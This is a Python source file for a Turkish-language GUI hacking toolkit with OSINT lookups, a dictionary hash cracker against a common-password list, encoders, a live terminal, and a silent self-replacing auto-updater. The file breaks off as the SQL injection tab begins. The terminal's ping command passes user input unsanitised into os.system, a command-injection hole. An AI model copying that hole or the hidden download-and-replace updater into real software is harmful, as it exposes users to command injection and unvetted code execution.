#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# realwhitehathacker12_v21.py - OTOMATİK GÜNCELLEMELİ VERSİYON

import tkinter as tk
from tkinter import ttk, filedialog, scrolledtext, messagebox, simpledialog, colorchooser
import threading
import time
import socket
import requests
import os
import random
import json
import re
import ssl
import sys
import hashlib
import base64
import ftplib
import subprocess
import tempfile
import shutil
from datetime import datetime
import ipaddress
from collections import defaultdict
import queue
import warnings
warnings.filterwarnings('ignore')

# Gerekli kütüphaneler
try:
    from bs4 import BeautifulSoup
    bs4_available = True
except ImportError:
    bs4_available = False

try:
    import whois
    whois_available = True
except ImportError:
    whois_available = False

try:
    import dns.resolver
    dns_available = True
except ImportError:
    dns_available = False

# ------------------------------------------------------------
# OTOMATİK GÜNCELLEME MODÜLÜ
# ------------------------------------------------------------
class AutoUpdater:
    def __init__(self):
        self.current_version = "21.0"  # Mevcut versiyon
        # GitHub raw URL - Kendi GitHub reponuzun adresini koyun
        self.version_url = "https://raw.githubusercontent.com/KULLANICI_ADI/REPO_ADI/main/version.json"
        self.exe_url = "https://github.com/KULLANICI_ADI/REPO_ADI/releases/latest/download/realwhitehathacker12.exe"
        
    def check_for_updates(self):
        """Yeni versiyon kontrolü"""
        try:
            resp = requests.get(self.version_url, timeout=5)
            if resp.status_code == 200:
                data = resp.json()
                latest_version = data.get("version", "0")
                changelog = data.get("changelog", "")
                force_update = data.get("force_update", False)
                
                if self.compare_versions(latest_version, self.current_version) > 0:
                    return True, latest_version, changelog, force_update
            return False, None, None, False
        except Exception as e:
            print(f"Güncelleme kontrol hatası: {e}")
            return False, None, None, False
    
    def compare_versions(self, v1, v2):
        """Versiyon karşılaştırma"""
        v1_parts = [int(x) for x in v1.split('.')]
        v2_parts = [int(x) for x in v2.split('.')]
        for i in range(max(len(v1_parts), len(v2_parts))):
            a = v1_parts[i] if i < len(v1_parts) else 0
            b = v2_parts[i] if i < len(v2_parts) else 0
            if a != b:
                return 1 if a > b else -1
        return 0
    
    def download_update(self, progress_callback=None):
        """Güncellemeyi indir"""
        try:
            temp_exe = os.path.join(tempfile.gettempdir(), "realwhitehathacker12_new.exe")
            
            resp = requests.get(self.exe_url, stream=True, timeout=30)
            total_size = int(resp.headers.get('content-length', 0))
            
            downloaded = 0
            with open(temp_exe, 'wb') as f:
                for chunk in resp.iter_content(chunk_size=8192):
                    f.write(chunk)
                    downloaded += len(chunk)
                    if progress_callback and total_size > 0:
                        progress_callback(downloaded / total_size * 100)
            
            return temp_exe
        except Exception as e:
            print(f"İndirme hatası: {e}")
            return None
    
    def apply_update(self, new_exe_path):
        """Güncellemeyi uygula"""
        try:
            current_exe = sys.executable
            current_dir = os.path.dirname(current_exe)
            
            script_path = os.path.join(current_dir, "update_temp.bat")
            with open(script_path, 'w', encoding='utf-8') as f:
                f.write(f'''@echo off
title realwhitehathacker12 - Güncelleme Uygulanıyor
echo ================================================
echo    realwhitehathacker12 - Güncelleme Uygulanıyor
echo ================================================
echo.
echo Eski dosya siliniyor...
timeout /t 2 /nobreak >nul
del /f /q "{current_exe}" 2>nul
echo Yeni dosya kopyalanıyor...
copy /y "{new_exe_path}" "{current_exe}" >nul
echo Güncelleme tamamlandı!
echo.
echo Program yeniden başlatılıyor...
timeout /t 2 /nobreak >nul
start "" "{current_exe}"
del "%~f0"
''')
            
            subprocess.Popen(script_path, shell=True, creationflags=subprocess.CREATE_NO_WINDOW)
            sys.exit(0)
            
        except Exception as e:
            print(f"Güncelleme hatası: {e}")
            return False

# ------------------------------------------------------------
# TEMA YÖNETİCİSİ
# ------------------------------------------------------------
class ThemeManager:
    THEMES = {
        "dark": {"bg": "#0a0a0a", "fg": "#00ff00", "button_bg": "#3a3a3a", "button_fg": "#ffffff", "entry_bg": "#1a1a1a", "notebook_bg": "#2a2a2a"},
        "light": {"bg": "#f0f0f0", "fg": "#000000", "button_bg": "#d0d0d0", "button_fg": "#000000", "entry_bg": "#ffffff", "notebook_bg": "#e0e0e0"},
        "blue": {"bg": "#0a1a2a", "fg": "#00ccff", "button_bg": "#1a3a5a", "button_fg": "#00ccff", "entry_bg": "#0a2a3a", "notebook_bg": "#1a2a3a"},
        "matrix": {"bg": "#000000", "fg": "#00ff00", "button_bg": "#003300", "button_fg": "#00ff00", "entry_bg": "#001100", "notebook_bg": "#002200"},
        "red": {"bg": "#1a0a0a", "fg": "#ff4444", "button_bg": "#3a1a1a", "button_fg": "#ff4444", "entry_bg": "#2a1a1a", "notebook_bg": "#3a1a1a"},
        "cyan": {"bg": "#0a1a1a", "fg": "#00ffff", "button_bg": "#1a3a3a", "button_fg": "#00ffff", "entry_bg": "#0a2a2a", "notebook_bg": "#1a3a3a"}
    }
    
    def __init__(self):
        self.current_theme = "dark"
    
    def get_colors(self):
        return self.THEMES[self.current_theme]
    
    def set_theme(self, theme_name):
        if theme_name in self.THEMES:
            self.current_theme = theme_name
            return self.THEMES[theme_name]
        return None
    
    def get_all_themes(self):
        return list(self.THEMES.keys())

# ------------------------------------------------------------
# GELİŞMİŞ OSINT MODÜLLERİ
# ------------------------------------------------------------
class OSINTFramework:
    def __init__(self, log_callback=None):
        self.log_callback = log_callback
        self.session = requests.Session()
        self.session.headers.update({"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"})
    
    def log(self, msg):
        if self.log_callback:
            self.log_callback(msg)
    
    def search_google(self, query):
        try:
            return [f"https://www.google.com/search?q={query} (Google linki)"]
        except:
            return ["Google araması yapılamadı"]
    
    def search_github(self, username):
        results = []
        try:
            url = f"https://api.github.com/users/{username}"
            resp = self.session.get(url, timeout=10)
            if resp.status_code == 200:
                data = resp.json()
                results.append(f"GitHub Kullanıcı: {data.get('login', 'N/A')}")
                results.append(f"  İsim: {data.get('name', 'N/A')}")
                results.append(f"  Repo Sayısı: {data.get('public_repos', 0)}")
                results.append(f"  Takipçi: {data.get('followers', 0)}")
                results.append(f"  Profil: {data.get('html_url', 'N/A')}")
            else:
                results.append(f"GitHub kullanıcısı bulunamadı: {username}")
        except:
            results.append(f"GitHub API hatası")
        return results
    
    def search_shodan(self, ip):
        results = [f"Shodan IP: {ip}", "  API key gereklidir. shodan.io adresinden alınabilir."]
        return results
    
    def search_haveibeenpwned(self, email):
        results = []
        try:
            url = f"https://haveibeenpwned.com/api/v3/breachedaccount/{email}"
            headers = {"hibp-api-key": "YOUR_API_KEY"}
            resp = self.session.get(url, headers=headers, timeout=10)
            if resp.status_code == 200:
                breaches = resp.json()
                results.append(f"🔥 Bu email {len(breaches)} veri ihlalinde bulundu!")
                for b in breaches[:5]:
                    results.append(f"  - {b.get('Name', 'Unknown')}: {b.get('BreachDate', 'Tarih yok')}")
            elif resp.status_code == 404:
                results.append("✅ Bu email herhangi bir veri ihlalinde bulunamadı.")
            else:
                results.append("API key gereklidir. haveibeenpwned.com API key alın.")
        except:
            results.append("HaveIBeenPwned kontrolü yapılamadı.")
        return results
    
    def search_emailrep(self, email):
        results = []
        try:
            url = f"https://emailrep.io/{email}"
            resp = self.session.get(url, timeout=10)
            if resp.status_code == 200:
                data = resp.json()
                results.append(f"Email Reputation: {data.get('reputation', 'N/A')}")
                results.append(f"  Spam risk: {data.get('details', {}).get('spam', 'N/A')}")
                results.append(f"  Suspicious: {data.get('details', {}).get('suspicious', 'N/A')}")
            else:
                results.append("EmailRep.io sorgusu başarısız")
        except:
            results.append("EmailRep.io sorgusu yapılamadı")
        return results
    
    def search_phone(self, phone):
        results = [f"Telefon: {phone}", f"  Google'da ara: https://www.google.com/search?q={phone}"]
        return results
    
    def search_social_media(self, username):
        platforms = {
            "Twitter": f"https://twitter.com/{username}",
            "Instagram": f"https://instagram.com/{username}",
            "Facebook": f"https://facebook.com/{username}",
            "LinkedIn": f"https://linkedin.com/in/{username}",
            "GitHub": f"https://github.com/{username}",
            "Reddit": f"https://reddit.com/user/{username}",
            "YouTube": f"https://youtube.com/@{username}",
            "TikTok": f"https://tiktok.com/@{username}",
            "Pinterest": f"https://pinterest.com/{username}",
            "Snapchat": f"https://snapchat.com/add/{username}",
            "Telegram": f"https://t.me/{username}"
        }
        results = [f"Sosyal Medya Araması: {username}"]
        for platform, url in platforms.items():
            results.append(f"  {platform}: {url}")
        return results
    
    def search_domain(self, domain):
        results = [f"Domain: {domain}"]
        if whois_available:
            try:
                w = whois.whois(domain)
                results.append(f"  Kayıt: {w.registrar}")
                results.append(f"  Oluşturma: {w.creation_date}")
                results.append(f"  Bitiş: {w.expiration_date}")
            except:
                results.append("  Whois bilgisi alınamadı")
        try:
            ip = socket.gethostbyname(domain)
            results.append(f"  IP: {ip}")
        except:
            pass
        subdomains = ["www", "mail", "ftp", "admin", "dev", "test", "api", "blog", "shop", "cpanel", "webmail", "vpn"]
        results.append(f"  Olası Subdomainler:")
        for sub in subdomains:
            results.append(f"    - {sub}.{domain}")
        return results
    
    def search_email(self, email):
        results = [f"📧 Email OSINT: {email}", "="*50]
        domain = email.split('@')[1] if '@' in email else ''
        results.append(f"  Domain: {domain}")
        
        if dns_available:
            try:
                mx_records = dns.resolver.resolve(domain, 'MX')
                results.append(f"  MX Kayıtları:")
                for mx in mx_records:
                    results.append(f"    - {mx.exchange} (Priority: {mx.preference})")
            except:
                pass
        
        results.append(f"\n  Google Araması:")
        results.append(f"    https://www.google.com/search?q={email}")
        results.extend(self.search_haveibeenpwned(email))
        results.extend(self.search_emailrep(email))
        
        username = email.split('@')[0]
        results.append(f"\n  Olası Sosyal Medya Profilleri (kullanıcı adı: {username}):")
        social_sites = ["twitter.com", "instagram.com", "github.com", "linkedin.com", "reddit.com", "facebook.com"]
        for site in social_sites:
            results.append(f"    https://{site}/{username}")
        return results

# ------------------------------------------------------------
# HASH CRACKER SINIFI
# ------------------------------------------------------------
class HashCracker:
    def __init__(self, wordlist_callback=None):
        self.wordlist = []
        self.wordlist_callback = wordlist_callback
        self.hash_types = {
            "md5": lambda x: hashlib.md5(x.encode()).hexdigest(),
            "sha1": lambda x: hashlib.sha1(x.encode()).hexdigest(),
            "sha256": lambda x: hashlib.sha256(x.encode()).hexdigest(),
            "sha512": lambda x: hashlib.sha512(x.encode()).hexdigest(),
        }
    
    def set_wordlist(self, wordlist):
        self.wordlist = wordlist
    
    def crack_hash(self, target_hash, hash_type="md5"):
        for word in self.wordlist:
            if self.hash_types[hash_type](word) == target_hash:
                return word
        return None
    
    def identify_hash(self, hash_string):
        hash_len = len(hash_string)
        if hash_len == 32:
            return "md5"
        elif hash_len == 40:
            return "sha1"
        elif hash_len == 64:
            return "sha256"
        elif hash_len == 128:
            return "sha512"
        else:
            return "unknown"

# ------------------------------------------------------------
# ENCODER/DECODER SINIFI
# ------------------------------------------------------------
class EncoderDecoder:
    @staticmethod
    def encode_base64(text):
        return base64.b64encode(text.encode()).decode()
    
    @staticmethod
    def decode_base64(text):
        try:
            return base64.b64decode(text).decode()
        except:
            return "Geçersiz Base64"
    
    @staticmethod
    def encode_hex(text):
        return text.encode().hex()
    
    @staticmethod
    def decode_hex(text):
        try:
            return bytes.fromhex(text).decode()
        except:
            return "Geçersiz HEX"
    
    @staticmethod
    def encode_url(text):
        import urllib.parse
        return urllib.parse.quote(text)
    
    @staticmethod
    def decode_url(text):
        import urllib.parse
        return urllib.parse.unquote(text)
    
    @staticmethod
    def encode_rot13(text):
        result = []
        for c in text:
            if 'a' <= c <= 'z':
                result.append(chr((ord(c) - ord('a') + 13) % 26 + ord('a')))
            elif 'A' <= c <= 'Z':
                result.append(chr((ord(c) - ord('A') + 13) % 26 + ord('A')))
            else:
                result.append(c)
        return ''.join(result)

# ------------------------------------------------------------
# LIVE TERMINAL SINIFI
# ------------------------------------------------------------
class LiveTerminal:
    def __init__(self, parent, on_command=None, log_callback=None):
        self.parent = parent
        self.on_command = on_command
        self.log_callback = log_callback
        self.history = []
        self.history_index = 0
        
        self.frame = tk.Frame(parent, bg='black')
        self.display = scrolledtext.ScrolledText(self.frame, bg='black', fg='#00ff00', 
                                                  font=('Consolas', 10), wrap=tk.WORD)
        self.display.pack(fill=tk.BOTH, expand=True, padx=5, pady=5)
        self.display.config(state=tk.DISABLED)
        
        input_frame = tk.Frame(self.frame, bg='black')
        input_frame.pack(fill=tk.X, padx=5, pady=5)
        
        self.prompt_label = tk.Label(input_frame, text="$>", bg='black', fg='#00ff00', font=('Consolas', 11, 'bold'))
        self.prompt_label.pack(side=tk.LEFT, padx=5)
        
        self.input_entry = tk.Entry(input_frame, bg='#001100', fg='#00ff00', font=('Consolas', 11), 
                                     insertbackground='#00ff00')
        self.input_entry.pack(side=tk.LEFT, fill=tk.X, expand=True, padx=5)
        self.input_entry.bind('<Return>', self.execute_command)
        self.input_entry.bind('<Up>', self.history_up)
        self.input_entry.bind('<Down>', self.history_down)
        
        self.write("╔════════════════════════════════════════════════════════════════╗\n", "cyan")
        self.write("║     realwhitehathacker12 Ultimate v21.0 - LIVE TERMINAL         ║\n", "cyan")
        self.write("╚════════════════════════════════════════════════════════════════╝\n", "cyan")
        self.write("\nKullanılabilir komutlar:\n", "green")
        self.write("  help, clear, exit, whoami, date, ping <host>, sysinfo\n", "white")
        self.write("  scan <target>, list, vuln, wordlist\n", "white")
        self.write("="*70 + "\n", "yellow")
    
    def write(self, text, color="white"):
        self.display.config(state=tk.NORMAL)
        self.display.insert(tk.END, text)
        self.display.see(tk.END)
        self.display.config(state=tk.DISABLED)
    
    def execute_command(self, event=None):
        command = self.input_entry.get().strip()
        if command:
            self.write(f"\n$> {command}\n", "green")
            self.history.append(command)
            self.history_index = len(self.history)
            self.input_entry.delete(0, tk.END)
            
            if self.on_command:
                result = self.on_command(command)
                if result:
                    self.write(result + "\n")
            else:
                self.process_command(command)
    
    def process_command(self, command):
        cmd_parts = command.split()
        if not cmd_parts:
            return
        cmd = cmd_parts[0].lower()
        
        if cmd == "help":
            self.write("\nKOMUTLAR:\n", "cyan")
            self.write("  help          - Bu yardım mesajı\n", "white")
            self.write("  clear         - Ekranı temizle\n", "white")
            self.write("  exit          - Çıkış (pencereyi kapatır)\n", "white")
            self.write("  whoami        - Kullanıcı bilgisi\n", "white")
            self.write("  date          - Tarih ve saat\n", "white")
            self.write("  ping <host>   - Host ping testi\n", "white")
            self.write("  scan <target> - Hedef tarama başlat\n", "white")
            self.write("  list          - Hedef listesini göster\n", "white")
            self.write("  vuln          - Bulunan zafiyetleri göster\n", "white")
            self.write("  sysinfo       - Sistem bilgisi\n", "white")
            self.write("  wordlist      - Wordlist bilgisi\n\n", "white")
        elif cmd == "clear":
            self.display.config(state=tk.NORMAL)
            self.display.delete(1.0, tk.END)
            self.display.config(state=tk.DISABLED)
        elif cmd == "whoami":
            import getpass
            self.write(f"Kullanıcı: {getpass.getuser()}\n", "cyan")
        elif cmd == "date":
            self.write(f"{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n", "cyan")
        elif cmd == "ping" and len(cmd_parts) > 1:
            host = cmd_parts[1]
            response = os.system(f"ping -n 1 {host} > nul 2>&1")
            if response == 0:
                self.write(f"{host} - Aktif\n", "green")
            else:
                self.write(f"{host} - Pasif\n", "red")
        elif cmd == "sysinfo":
            self.write(f"Python: {sys.version}\n", "cyan")
            self.write(f"Platform: {sys.platform}\n", "cyan")
        elif cmd == "exit":
            self.write("Program kapatılıyor...\n", "yellow")
            self.parent.quit()
        else:
            self.write(f"Bilinmeyen komut: {command}. 'help' yazın.\n", "red")
    
    def history_up(self, event):
        if self.history_index > 0:
            self.history_index -= 1
            self.input_entry.delete(0, tk.END)
            self.input_entry.insert(0, self.history[self.history_index])
    
    def history_down(self, event):
        if self.history_index < len(self.history) - 1:
            self.history_index += 1
            self.input_entry.delete(0, tk.END)
            self.input_entry.insert(0, self.history[self.history_index])
        elif self.history_index == len(self.history) - 1:
            self.history_index = len(self.history)
            self.input_entry.delete(0, tk.END)
    
    def pack(self, **kwargs):
        self.frame.pack(**kwargs)
    
    def pack_forget(self):
        self.frame.pack_forget()

# ------------------------------------------------------------
# ANA UYGULAMA SINIFI
# ------------------------------------------------------------
class RealWhiteHatHacker12Ultimate:
    def __init__(self, root):
        self.root = root
        self.theme_manager = ThemeManager()
        self.hash_cracker = HashCracker()
        self.encoder_decoder = EncoderDecoder()
        self.osint = OSINTFramework(self.log)
        self.updater = AutoUpdater()
        self.apply_theme()
        
        self.root.title("realwhitehathacker12 Ultimate - LIVE TERMINAL v21.0")
        self.root.geometry("1500x950")
        self.root.minsize(1200, 700)
        
        # Veri yapıları
        self.targets = []
        self.active_threads = []
        self.stop_flag = False
        self.session = requests.Session()
        self.session.verify = False
        self.vulnerabilities = []
        self.log_file = None
        self.custom_payloads = []
        self.scan_start_time = None
        self.message_queue = queue.Queue()
        
        # Wordlist
        self.wordlist = ["password", "admin", "123456", "letmein", "qwerty", "abc123", 
                        "admin123", "root", "toor", "passw0rd", "password123", "secret",
                        "admin", "login", "wp-admin", "backup", "uploads", "config", "database", "sql"]
        
        self.hash_cracker.set_wordlist(self.wordlist)
        
        # Ayarlar
        self.settings = {
            "thread_count": 15,
            "timeout": 5,
            "deep_scan": True,
            "save_logs": True
        }
        
        self.init_log()
        self.create_widgets()
        self.load_custom_payloads()
        self.start_ui_updater()
        
        # Program başlangıcında güncelleme kontrolü
        self.root.after(3000, self.check_for_updates_background)
        
    def start_ui_updater(self):
        def update_ui():
            try:
                while True:
                    msg, level = self.message_queue.get_nowait()
                    self._display_log(msg, level)
            except queue.Empty:
                pass
            finally:
                self.root.after(50, update_ui)
        self.root.after(50, update_ui)
    
    def apply_theme(self):
        colors = self.theme_manager.get_colors()
        self.root.configure(bg=colors["bg"])
        style = ttk.Style()
        style.theme_use('default')
        style.configure('TNotebook', background=colors["notebook_bg"])
        style.configure('TNotebook.Tab', background=colors["button_bg"], foreground=colors["fg"])
        for widget in self.root.winfo_children():
            self.update_widget_colors(widget, colors)
    
    def update_widget_colors(self, widget, colors):
        try:
            if isinstance(widget, tk.Frame):
                widget.configure(bg=colors["bg"])
            elif isinstance(widget, tk.LabelFrame):
                widget.configure(bg=colors["bg"], fg=colors["fg"])
            elif isinstance(widget, tk.Label):
                widget.configure(bg=colors["bg"], fg=colors["fg"])
            elif isinstance(widget, tk.Button):
                if widget['bg'] not in ['#00aa00', '#aa0000', '#555555', '#8800aa', '#0066aa']:
                    widget.configure(bg=colors["button_bg"], fg=colors["button_fg"])
            elif isinstance(widget, tk.Entry):
                widget.configure(bg=colors["entry_bg"], fg=colors["entry_fg"])
            elif isinstance(widget, tk.Listbox):
                widget.configure(bg='black', fg=colors["fg"])
            for child in widget.winfo_children():
                self.update_widget_colors(child, colors)
        except:
            pass
    
    def change_theme(self):
        theme_window = tk.Toplevel(self.root)
        theme_window.title("Tema Seçimi")
        theme_window.geometry("300x400")
        theme_window.configure(bg=self.theme_manager.get_colors()["bg"])
        theme_window.transient(self.root)
        
        tk.Label(theme_window, text="🎨 Tema Seçin", font=('Arial', 14, 'bold'),
                bg=self.theme_manager.get_colors()["bg"], fg=self.theme_manager.get_colors()["fg"]).pack(pady=10)
        
        frame = tk.Frame(theme_window, bg=self.theme_manager.get_colors()["bg"])
        frame.pack(pady=10)
        
        for theme_name in self.theme_manager.get_all_themes():
            btn = tk.Button(frame, text=theme_name.upper(), 
                          command=lambda t=theme_name: self.set_theme_and_close(t, theme_window),
                          bg='#3a3a3a', fg='white', width=20, height=1)
            btn.pack(pady=3)
        
        tk.Button(theme_window, text="🎨 Özel Renk Seç", command=self.custom_color, 
                 bg='#0066aa', fg='white', width=20, height=1).pack(pady=10)
    
    def custom_color(self):
        color = colorchooser.askcolor(title="Arkaplan Rengi Seç")
        if color[1]:
            self.root.configure(bg=color[1])
            self.log(f"Özel renk ayarlandı: {color[1]}", "INFO")
    
    def set_theme_and_close(self, theme_name, window):
        self.theme_manager.set_theme(theme_name)
        self.apply_theme()
        window.destroy()
        self.terminal_write(f"Tema değiştirildi: {theme_name}\n", "green")
    
    def init_log(self):
        log_dir = "logs"
        if not os.path.exists(log_dir):
            os.makedirs(log_dir)
        log_name = f"scan_{datetime.now().strftime('%Y%m%d_%H%M%S')}.log"
        self.log_file = open(os.path.join(log_dir, log_name), 'w', encoding='utf-8')
    
    def load_custom_payloads(self):
        payloads_file = "custom_payloads.json"
        if os.path.exists(payloads_file):
            try:
                with open(payloads_file, 'r') as f:
                    self.custom_payloads = json.load(f)
            except:
                pass
    
    def save_custom_payloads(self):
        with open("custom_payloads.json", 'w') as f:
            json.dump(self.custom_payloads, f, indent=2)
    
    def terminal_write(self, msg, color="white"):
        if hasattr(self, 'live_terminal'):
            self.live_terminal.write(msg, color)
    
    def log(self, msg, level="INFO"):
        self.message_queue.put((msg, level))
    
    def _display_log(self, msg, level="INFO"):
        timestamp = datetime.now().strftime('%H:%M:%S')
        color_map = {"INFO": "white", "VULN": "red", "ERROR": "red", "SUCCESS": "green", "WARNING": "yellow"}
        color = color_map.get(level, "white")
        log_msg = f"[{timestamp}] [{level}] {msg}\n"
        self.terminal_write(log_msg, color)
        if self.settings["save_logs"] and self.log_file:
            self.log_file.write(log_msg)
            self.log_file.flush()
    
    def terminal_command_handler(self, command):
        cmd_parts = command.split()
        if not cmd_parts:
            return ""
        cmd = cmd_parts[0].lower()
        
        if cmd == "scan" and len(cmd_parts) > 1:
            target = cmd_parts[1]
            if not target.startswith(('http://', 'https://')):
                target = 'http://' + target
            self.targets = [target]
            self.terminal_write(f"\nTarama başlatılıyor: {target}\n", "yellow")
            self.start_scan()
            return ""
        elif cmd == "list":
            if self.targets:
                return f"Hedefler:\n  " + "\n  ".join(self.targets) + "\n"
            else:
                return "Hedef listesi boş.\n"
        elif cmd == "vuln":
            if self.vulnerabilities:
                result = f"Bulunan zafiyetler ({len(self.vulnerabilities)}):\n"
                for v in self.vulnerabilities:
                    result += f"  - {v.get('type', 'Unknown')}: {v.get('url', 'N/A')}\n"
                return result
            else:
                return "Henüz zafiyet bulunamadı.\n"
        elif cmd == "wordlist":
            return f"Wordlist boyutu: {len(self.wordlist)} kelime\n"
        return None
    
    # ========== GÜNCELLEME FONKSİYONLARI ==========
    
    def check_for_updates_manual(self):
        """Manuel güncelleme kontrolü (buton ile)"""
        self.log("Güncelleme kontrol ediliyor...", "INFO")
        
        def check():
            has_update, new_version, changelog, force_update = self.updater.check_for_updates()
            
            if has_update:
                self.root.after(0, lambda: self.show_update_dialog(new_version, changelog, force_update))
            else:
                self.root.after(0, lambda: self.log("Program güncel.", "SUCCESS"))
                self.root.after(0, lambda: messagebox.showinfo("Güncelleme Yok", f"Programınız güncel! (Versiyon {self.updater.current_version})"))
        
        threading.Thread(target=check, daemon=True).start()
    
    def check_for_updates_background(self):
        """Arka planda güncelleme kontrolü (başlangıçta)"""
        def check():
            time.sleep(2)
            has_update, new_version, changelog, force_update = self.updater.check_for_updates()
            
            if has_update:
                if force_update:
                    self.root.after(0, lambda: self.show_update_dialog(new_version, changelog, force_update))
                else:
                    self.root.after(0, lambda: self.log(f"🔔 Yeni güncelleme mevcut! Versiyon {new_version}", "WARNING"))
                    self.root.after(0, lambda: self.update_status_label.config(text=f"🔔 Yeni güncelleme v{new_version} mevcut!"))
        
        threading.Thread(target=check, daemon=True).start()
    
    def show_update_dialog(self, new_version, changelog, force_update):
        """Güncelleme diyalog penceresi"""
        update_window = tk.Toplevel(self.root)
        update_window.title("Yeni Güncelleme Mevcut")
        update_window.geometry("500x400")
        update_window.configure(bg='#1a1a1a')
        update_window.transient(self.root)
        update_window.grab_set()
        
        tk.Label(update_window, text="🔄 YENİ GÜNCELLEME MEVCUT!", 
                 font=('Arial', 14, 'bold'), fg='#ffaa00', bg='#1a1a1a').pack(pady=10)
        
        tk.Label(update_window, text=f"Yeni Versiyon: {new_version}", 
                 font=('Arial', 12), fg='#00ff00', bg='#1a1a1a').pack(pady=5)
        
        tk.Label(update_window, text="Değişiklikler:", font=('Arial', 11, 'bold'), 
                 fg='white', bg='#1a1a1a').pack(anchor='w', padx=20, pady=5)
        
        changelog_text = scrolledtext.ScrolledText(update_window, bg='black', fg='#00ff00', 
                                                    height=8, font=('Consolas', 9))
        changelog_text.pack(fill=tk.BOTH, expand=True, padx=20, pady=5)
        changelog_text.insert(tk.END, changelog)
        changelog_text.config(state=tk.DISABLED)
        
        progress_var = tk.DoubleVar()
        progress_bar = ttk.Progressbar(update_window, variable=progress_var, length=400, mode='determinate')
        progress_bar.pack(pady=10)
        
        status_label = tk.Label(update_window, text="", fg='white', bg='#1a1a1a', font=('Arial', 9))
        status_label.pack(pady=5)
        
        def start_update():
            def update_progress(percent):
                progress_var.set(percent)
                status_label.config(text=f"İndiriliyor: %{percent:.1f}")
                update_window.update_idletasks()
            
            status_label.config(text="Güncelleme indiriliyor...")
            new_exe = self.updater.download_update(update_progress)
            
            if new_exe:
                status_label.config(text="Güncelleme uygulanıyor...")
                update_window.update()
                time.sleep(1)
                self.updater.apply_update(new_exe)
            else:
                status_label.config(text="İndirme hatası! İnternet bağlantınızı kontrol edin.")
                messagebox.showerror("Hata", "Güncelleme indirilemedi!")
        
        btn_frame = tk.Frame(update_window, bg='#1a1a1a')
        btn_frame.pack(pady=10)
        
        tk.Button(btn_frame, text="HEMEN GÜNCELLE", command=start_update, 
                  bg='#00aa00', fg='white', font=('Arial', 10, 'bold'), width=15).pack(side=tk.LEFT, padx=5)
        
        if not force_update:
            tk.Button(btn_frame, text="SONRA HATIRLAT", command=update_window.destroy, 
                      bg='#555555', fg='white', font=('Arial', 10), width=15).pack(side=tk.LEFT, padx=5)
    
    def create_widgets(self):
        colors = self.theme_manager.get_colors()
        
        main_paned = ttk.PanedWindow(self.root, orient=tk.HORIZONTAL)
        main_paned.pack(fill=tk.BOTH, expand=True, padx=5, pady=5)
        
        left_frame = tk.Frame(main_paned, bg=colors["bg"])
        main_paned.add(left_frame, weight=1)
        
        right_frame = tk.Frame(main_paned, bg=colors["bg"])
        main_paned.add(right_frame, weight=2)
        
        control_frame = tk.Frame(left_frame, bg='#1a1a1a')
        control_frame.pack(fill=tk.X, pady=5)
        
        self.start_btn = tk.Button(control_frame, text="▶ BAŞLAT", bg='#00aa00', fg='white', 
                                    font=('Arial', 11, 'bold'), width=9, command=self.start_scan)
        self.start_btn.pack(side=tk.LEFT, padx=3, pady=5)
        
        self.stop_btn = tk.Button(control_frame, text="■ DURDUR", bg='#aa0000', fg='white',
                                   font=('Arial', 11, 'bold'), width=9, command=self.stop_scan)
        self.stop_btn.pack(side=tk.LEFT, padx=3, pady=5)
        
        self.clear_btn = tk.Button(control_frame, text="🗑 TEMİZLE", bg='#555555', fg='white',
                                    font=('Arial', 11, 'bold'), width=9, command=self.clear_terminal)
        self.clear_btn.pack(side=tk.LEFT, padx=3, pady=5)
        
        self.theme_btn = tk.Button(control_frame, text="🎨 TEMA", bg='#8800aa', fg='white',
                                    font=('Arial', 11, 'bold'), width=9, command=self.change_theme)
        self.theme_btn.pack(side=tk.LEFT, padx=3, pady=5)
        
        self.update_btn = tk.Button(control_frame, text="🔄 GÜNCELLE", bg='#00aa88', fg='white',
                                     font=('Arial', 11, 'bold'), width=9, command=self.check_for_updates_manual)
        self.update_btn.pack(side=tk.LEFT, padx=3, pady=5)
        
        self.export_btn = tk.Button(control_frame, text="📁 EXPORT", bg='#0066aa', fg='white',
                                     font=('Arial', 11, 'bold'), width=9, command=self.export_results)
        self.export_btn.pack(side=tk.LEFT, padx=3, pady=5)
        
        self.progress_var = tk.DoubleVar()
        self.progress_bar = ttk.Progressbar(control_frame, variable=self.progress_var, length=180, mode='determinate')
        self.progress_bar.pack(side=tk.RIGHT, padx=10, pady=5)
        
        self.status_label = tk.Label(control_frame, text="Hazır", bg='#1a1a1a', fg='#00ff00', font=('Arial', 9))
        self.status_label.pack(side=tk.RIGHT, padx=10)
        
        self.update_status_label = tk.Label(control_frame, text="", bg='#1a1a1a', fg='#ffaa00', font=('Arial', 9))
        self.update_status_label.pack(side=tk.RIGHT, padx=10)
        
        notebook = ttk.Notebook(left_frame)
        notebook.pack(fill=tk.BOTH, expand=True, pady=5)
        
        self.create_settings_tab(notebook)
        self.create_targets_tab(notebook)
        self.create_report_tab(notebook)
        self.create_stats_tab(notebook)
        self.create_payload_tab(notebook)
        self.create_wordlist_tab(notebook)
        
        mod_notebook = ttk.Notebook(right_frame)
        mod_notebook.pack(fill=tk.BOTH, expand=True)
        
        self.create_web_tab(mod_notebook)
        self.create_network_tab(mod_notebook)
        self.create_exploit_tab(mod_notebook)
        self.create_osint_tab(mod_notebook)
        self.create_advanced_tab(mod_notebook)
        self.create_crypto_tab(mod_notebook)
        
        self.live_terminal = LiveTerminal(right_frame, self.terminal_command_handler, self.log)
        self.live_terminal.pack(side=tk.BOTTOM, fill=tk.BOTH, expand=True, pady=5)
        
        self.log("realwhitehathacker12 Ultimate v21.0 başlatıldı", "SUCCESS")
        self.log("Komutlar için 'help' yazın", "INFO")
    
    def clear_terminal(self):
        if hasattr(self, 'live_terminal'):
            self.live_terminal.display.config(state=tk.NORMAL)
            self.live_terminal.display.delete(1.0, tk.END)
            self.live_terminal.display.config(state=tk.DISABLED)
            self.live_terminal.write("Ekran temizlendi.\n", "yellow")
    
    # ========== WEB SEKMESİ ==========
    
    def create_web_tab(self, parent):
        tab = tk.Frame(parent, bg='#2a2a2a')
        parent.add(tab, text="🌐 Web")
        
        main_frame = tk.Frame(tab, bg='#2a2a2a')
        main_frame.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)
        
        tool_notebook = ttk.Notebook(main_frame)
        tool_notebook.pack(fill=tk.BOTH, expand=True)
        
        # ----- SQL INJECTION -----
        sqli_frame = tk.Frame(tool_notebook, bg='#2a2a2a')
        tool_notebook.add(sqli_frame, text="💉 SQL Injection")
        
